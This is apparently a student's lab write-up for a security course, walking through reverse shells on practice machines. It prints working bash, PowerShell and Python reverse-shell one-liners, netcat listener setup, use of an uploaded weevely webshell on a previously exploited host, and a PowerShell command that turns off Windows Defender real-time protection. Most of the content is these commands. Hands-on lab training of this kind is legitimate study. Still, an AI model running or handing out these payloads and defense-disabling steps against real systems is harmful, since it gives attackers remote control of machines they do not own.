# Reverse Shells
A reverse shell occurs when we convince the target to connect to the attacker. This vastly simplifies command and control because firewall egress rules are nearly always more permissive than ingress rules. Even so, Windows 10 will present us with a problem. 

### Bash Reverse Shell on Linux
In the spirit of living off the land, we will spend some time using target native tools (as opposed to uploading or installing nc on the target) to create a command and control channel between the target and kali. The "target" is not actually a pen testing target but just a generic Rocky 8.5 Linux server that we can practice on. Some exercises will leverage our previously exploited systems.
1. Login to sec335-rocky(10.0.17.200) from kali using ssh and your cyber.local credentials: `ssh first.last@10.0.17.200`
2. Determine your DHCP address for your kali vm's eth0: `ip a`
> NOTE: Just open a new instance of cmd and use the command in that instead of exiting the ssh session
3. On Kali, create an nc listener on 4449/tcp: `nc -nlvp 4449`
4. On Rocky use a native bash reverse shell to connect back to your listener: `/bin/bash -i >& /dev/tcp/10.0.17.82/4449 0>&1`

Now you can use the `nc` session to execute commands. 

### Traffic Analysis of Bash Reverse Shell
You can make a Wireshark capture on tcp.port==4449 and see the commands you executed on the TCP Stream. Now you can try this out on Pippen by leveraging an uploaded webshell or reverse shell on to run a similar command and connect back to a listener. You may need to upload a small shell script to make this happen, particularly if you are using the simple-backdoor.php script.

1. Use one terminal to use the weevely script from lab 8.1: `weevely http://10.0.5.25/upload/owo.php funnypassword`
2. Enter a command: `ls`
3. In another terminal, create an nc listener again: `nc -nlvp 4449`
4. In pippin, use the native bash reverse shell to connect to the listener: `/bin/bash -i >& /dev/tcp/10.0.17.82/4449 0>&1`

![image](https://github.com/tkdkel/SEC-335-01/assets/71239751/46133e79-45a7-49ac-a788-de3f53dba243)

Like before, run a few commands to show that you're connected to the target. 

### Windows Powershell Reverse Shell
In order to access the Windows machine with `nc`, you need to shut off Windows Defender. Login to your Windows device and open up Powershell.
1. Turn off Windows Defender: `Set-MpPreference -DisableRealtimeMonitoring $true`
> NOTE: Make sure you're running Powershell as administrator
2. Back on Kali, open up a listening port: `nc -nlvp 4449`
3. On Windows, open cmd and run the following to get a Powershell reverse shell onto your Kali box: 
```
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();
[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName 
System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS
 ' + (pwd).Path + '> ';$sendbyte = 
([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```
> NOTE: Change ATTACKERIP and ATTACKERPORT to the eth0 IP on Kali and port you assigned to an nc listener

![image](https://github.com/tkdkel/SEC-335-01/assets/71239751/8d55abe7-1464-4a39-8155-ab3d3ff1b1a9)

Now you can execute commands on your Windows machine via your Kali box. Now we can finally go back to our rocky machine and get a Python reverse shell. I used [this](https://github.com/ylevalle/python36shells/blob/master/reverse_shell.py) script as a reference. 
1. ssh into rocky again if you disconnected: `ssh first.last@10.0.17.200`
2. Open a listener on port 4449: `nc -nlvp 4449`
3. Get a Python reverse shell using the following command: `python3 -c "import sys, socket, os, pty;s=socket.socket(socket.AF_INET, socket.SOCK_STREAM);s.connect(('HOST',PORT));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn('/bin/bash');"`
> NOTE: Replace `HOST` and `PORT` with the eth0 IP on Kali and port you assigned to an nc listener
4. Check the user you're connected to: `id`

![image](https://github.com/tkdkel/SEC-335-01/assets/71239751/d3ee14da-f5cd-4639-80a2-8e2e91a542ca)

# Reflection
### Issues
* I forgot to start up Powershell in administrator mode when turning off Windows Defender
* Reformatting the Python script took much longer than expected
* I forgot to replace ATTACKERHOST and ATTACKERPORT when I ran the Powershell reverse script

### What I Learned
* How to use bash, Powershell, and Python shells 
* How to set up a listening port and connect to it from another machine
* How to shut off Windows Defender using Powershell
* How to combine commands with a Python script